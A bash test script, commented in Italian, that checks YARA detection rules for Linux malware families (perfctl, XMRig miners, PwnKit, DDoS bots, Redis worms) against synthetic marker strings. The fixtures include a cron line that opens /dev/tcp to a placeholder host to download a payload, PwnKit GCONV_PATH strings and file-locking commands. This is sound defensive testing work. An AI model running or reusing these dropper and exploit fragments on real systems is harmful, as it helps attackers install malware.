#!/usr/bin/env bash
# Compila tutte le regole e verifica quelle STD000 su file sintetici (nessun campione reale, nessun codice eseguibile).
set -euo pipefail
here=$(cd "$(dirname "$0")/.." && pwd)
work=$(mktemp -d)
fail=0

for rule in "$here"/*.yar; do
  yarac "$rule" "$work/compiled.yarc"
  echo "compila  $(basename "$rule")"
done

elf_arm='\x7fELF\x01\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x03\x00\x28\x00'
elf_x86='\x7fELF\x01\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x03\x00\x03\x00'
mul='\x8b\xa6\x6c\x84'
delta='\x77\x41\x14\x5b'
blob='\x00\x16\x54\xd4\x13\x9c\xb4\x91\x00\xf2\x21\x9d\x06\x65\x23\x8c'
noarg='No instructions given.\x00'
checkin='%%s %%s %%d %%ld %%ld %%d %%s\x00'

expect() { # nome, contenuto, regole attese (separate da spazio, in ordine alfabetico)
  printf "$2" > "$work/$1"
  got=$(yara "$here/std000_pkgd.yar" "$work/$1" | awk '{print $1}' | sort | paste -sd' ' -)
  if [ "$got" = "$3" ]; then echo "ok       $1"; else echo "FAIL     $1: atteso '$3', ottenuto '$got'"; fail=1; fi
}

expect famiglia        "$elf_arm$mul$delta"            "STD000_family_string_cipher"
expect v5_blob         "$elf_arm$blob"                 "STD000_pkgd_v5"
expect v5_stringhe     "$elf_arm$noarg$checkin"        "STD000_pkgd_v5"
expect v5_completo     "$elf_arm$mul$delta$blob"       "STD000_family_string_cipher STD000_pkgd_v5"
expect una_costante    "$elf_arm$mul"                  ""
expect altra_arch      "$elf_x86$mul$delta"            ""
expect non_elf         "testo$mul$delta$blob"          ""
expect una_stringa     "$elf_arm$noarg"                ""

perl_expect() { # nome, contenuto, risultato atteso
  printf '%s' "$2" > "$work/$1"
  got=$(yara "$here/perlbot_irc_wei.yar" "$work/$1" | awk '{print $1}')
  if [ "$got" = "$3" ]; then echo "ok       $1"; else echo "FAIL     $1: atteso '$3', ottenuto '$got'"; fail=1; fi
}
perl_expect perlbot_due_indizi "PRIVMSG Aunixept: */* mIRC v7.25 CyberBot" "PerlBot_IRC_wei_variant"
perl_expect perlbot_un_indizio "PRIVMSG mIRC v7.25 CyberBot"               ""
perl_expect irc_legittimo      "PRIVMSG Accept: */*"                       ""

perfctl_expect() { # nome, contenuto, risultato atteso
  printf '%s' "$2" > "$work/$1"
  got=$(yara "$here/perfctl_dropper.yar" "$work/$1" | awk '{print $1}')
  if [ "$got" = "$3" ]; then echo "ok       $1"; else echo "FAIL     $1: atteso '$3', ottenuto '$got'"; fail=1; fi
}
perfctl_expect perfctl_dropper   "mkdir -p /tmp/.xdiag; ua=curl/7.74.9; KRI=kr httpd; az-v4.3" "Perfctl_Shell_Dropper"
perfctl_expect perfctl_due_indizi "mkdir -p /tmp/.xdiag; ua=curl/7.74.9; KRI=kr httpd"          ""
perfctl_expect senza_xdiag        "ua=curl/7.74.9; KRI=kr httpd; az-v4.3; /tmp/.perf.c"         ""

perfctl_bin_expect() { # nome, formato printf (byte binari ammessi), risultato atteso
  printf "$2" > "$work/$1"
  got=$(yara "$here/perfctl_dropper.yar" "$work/$1" | awk '{print $1}')
  if [ "$got" = "$3" ]; then echo "ok       $1"; else echo "FAIL     $1: atteso '$3', ottenuto '$got'"; fail=1; fi
}
elf64='\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\x3e\x00'
pad=$(printf 'A%.0s' $(seq 216))   # porta l'offset a 0xec
upxm='\x3d\xf2\xb7\x9b'
perfctl_bin_expect upx_magic_alterata "$elf64$pad${upxm}xx$upxm$upxm" "Perfctl_UPX_Modified_Magic"
perfctl_bin_expect upx_magic_spostata "$elf64${pad}x${upxm}xx$upxm$upxm" ""
perfctl_expect go_tor_onion "$(printf '\x7fELF')go1.19 %v.onion:%v HiddenServiceDir src/core/or/x.c" "Perfctl_Unpacked_Go_Tor"
perfctl_expect tor_senza_onion "$(printf '\x7fELF')go1.19 HiddenServiceDir src/core/or/x.c orport=" ""

xmr_expect() { # nome, contenuto (formato printf), risultato atteso
  printf "$2" > "$work/$1"
  got=$(yara "$here/postgresql_xmrig_xor.yar" "$work/$1" | awk '{print $1}' | sort | paste -sd' ' -)
  if [ "$got" = "$3" ]; then echo "ok       $1"; else echo "FAIL     $1: atteso '$3', ottenuto '$got'"; fail=1; fi
}
xmr_expect watch_runner   'D=/tmp/.x; PL=/look/xmrig.bin\n"$D/[kworker]" k="Jv42"' "PostgreSQL_XMRig_Watch_Runner"
xmr_expect watch_due      'D=/tmp/.x; "$D/[kworker]"'                              ""
xmr_expect kworker_unit   '[Service]\nExecStart=/tmp/.x/[kworker] -c /tmp/.x/config.json' "PostgreSQL_XMRig_Kworker_Service"
xmr_expect pwnkit_elf     '\x7fELFmodule UTF-8// PKEXEC// pkexec 2 GCONV_PATH=./.pkexec CHARSET=pkexec .pkexec/pkexec.so' "PwnKit_ly4k_Shared_Object"
xmr_expect pwnkit_non_elf 'module UTF-8// PKEXEC// pkexec 2 GCONV_PATH=./.pkexec CHARSET=pkexec .pkexec/pkexec.so' ""
xmr_expect pwnkit_script  'mkdir GCONV_PATH=.; gconv_init; /usr/bin/pkexec; CHARSET=PWNKIT' "PwnKit_Compile_On_Target_Script"
xmr_expect pkexec_legit   '/usr/bin/pkexec --help; gconv_init' ""

qk_expect() { # nome, contenuto (formato printf), risultato atteso
  printf "$2" > "$work/$1"
  got=$(yara "$here/qkuys_bot_75pro.yar" "$work/$1" | awk '{print $1}')
  if [ "$got" = "$3" ]; then echo "ok       $1"; else echo "FAIL     $1: atteso '$3', ottenuto '$got'"; fail=1; fi
}
qk_expect qkuys_bot       '\x7fELFAGENT %%s %%s %%s sshd: [guard] udp_ovh /dev/shm/.g --once' "Qkuys_DDoS_Bot_75Pro"
qk_expect qkuys_due_soli  '\x7fELFAGENT %%s %%s %%s sshd: [guard]'                           ""

ps_expect() { # nome, contenuto (formato printf), risultato atteso
  printf "$2" > "$work/$1"
  got=$(yara "$here/poseidon_spider_rupy_ldcfg.yar" "$work/$1" | awk '{print $1}' | sort | paste -sd' ' -)
  if [ "$got" = "$3" ]; then echo "ok       $1"; else echo "FAIL     $1: atteso '$3', ottenuto '$got'"; fail=1; fi
}
ps_expect poseidon_chiave   '\x7fELFPoseidonCustomChachaKey2026Secur'                                   "Poseidon_DDoS_Bot"
ps_expect poseidon_thread   '\x7fELFrust_flood_thread raknet_flood_thread system-net-d'                 "Poseidon_DDoS_Bot"
ps_expect poseidon_un_thread '\x7fELFrust_flood_thread'                                                 ""
ps_expect spider_tre        '\x7fELFspiderminer/2.0-xmr Spider-UA kawpow selftest'                       "Spider_Miner_DDoS_Agent"
ps_expect spider_due        '\x7fELFSpider-UA kawpow selftest'                                          ""
ps_expect rupy_tre          '\x7fELF/usr/local/bin/.sysupd chattr +i /etc/passwd tlsplusbypass'          "Rupy_Bot_ARM"
ps_expect unpacked_tre      '\x7fELFLinuxDdosWatch9F2C no space to drop miner --donate-level=0'          "Telnet_Miner_Client_Unpacked"
ps_expect rupy_due          '\x7fELF/usr/local/bin/.sysupd tlsplusbypass'                               ""

cr() { printf "$2" > "$work/$1"; got=$(yara "$here/redis_cron_rust_worm.yar" "$work/$1" | awk '{print $1}' | sort | paste -sd' ' -); if [ "$got" = "$3" ]; then echo "ok       $1"; else echo "FAIL     $1: atteso '$3', ottenuto '$got'"; fail=1; fi; }
cr redis_cron_due   '\\n* * * * * exec 6<>/dev/tcp/192.0.2.1/60000 && echo -n '"'"'GET /linux'"'"' >&6 && grep -q x'  "Redis_Cron_DevTcp_Dropper"
cr redis_cron_uno   'exec 6<>/dev/tcp/192.0.2.1/60000 GET /linux'                                         ""
cr redis_mod_tre    '\x7fELFRedisModule_GetApi RedisModule_CreateCommand RevShellCommand DoCommand'       "Redis_Module_SystemExec_RevShell"
cr redis_mod_due    '\x7fELFRedisModule_GetApi RedisModule_CreateCommand DoCommand'                      ""
cr rust_worm_tre    '\x7fELFsrc/exp/redis.rs src/exp/ssh.rs src/app/land.rs'                              "Rust_SSH_Redis_Worm_Unpacked"
cr rust_worm_due    '\x7fELFsrc/exp/redis.rs src/exp/ssh.rs'                                             ""

fl() { printf "$2" > "$work/$1"; got=$(yara "$here/flutter_downloader.yar" "$work/$1" | awk '{print $1}' | sort | paste -sd' ' -); if [ "$got" = "$3" ]; then echo "ok       $1"; else echo "FAIL     $1: atteso '$3', ottenuto '$got'"; fail=1; fi; }
fl flutter_tre  '# Flutter Botnet\nBOT=flutter.x86_64 /tmp/.m_http'          "Flutter_Botnet_Downloader_Script"
fl flutter_uno  '# Flutter Botnet\n'                                          ""
fl killer_tre   'for d in /proc/*; do ls -l /proc/$p/exe (deleted) kill -9'      "Proc_Exe_Deleted_Killer_Script"
fl killer_due   'ls -l /proc/$p/exe (deleted)'                                 ""

nw() { printf "$3" > "$work/$1"; got=$(yara "$here/$2.yar" "$work/$1" | awk '{print $1}' | sort | paste -sd' ' -); if [ "$got" = "$4" ]; then echo "ok       $1"; else echo "FAIL     $1: atteso '$4', ottenuto '$got'"; fail=1; fi; }
nw td_si      docker_td_agent  '.td-agent agent-linux --bypass'                  "Docker_TD_Installer_Script"
nw td_no      docker_td_agent  'agent-linux --bypass'                             ""
nw qv3_si     juan_qv3_bot     '\x7fELFQV3_HOST /tmp/.qv3u'                      "Juan_QV3_Bot"
nw qv3_no     juan_qv3_bot     '\x7fELFQV3_HOST'                                 ""
nw tv_si      adb_tv_worm      '\x7fELF/data/local/tmp/bdat /data/local/tmp/rtsh.sh' "ADB_TV_Worm_Loader"
nw tv_no      adb_tv_worm      '\x7fELF/data/local/tmp/bdat'                     ""
nw lua_si     redis_lua_miner  'scp-download-only miar32'                          "Redis_Lua_Escape_Dropper_Script"
nw lua_no     redis_lua_miner  'miar32'                                            ""

exit $fail
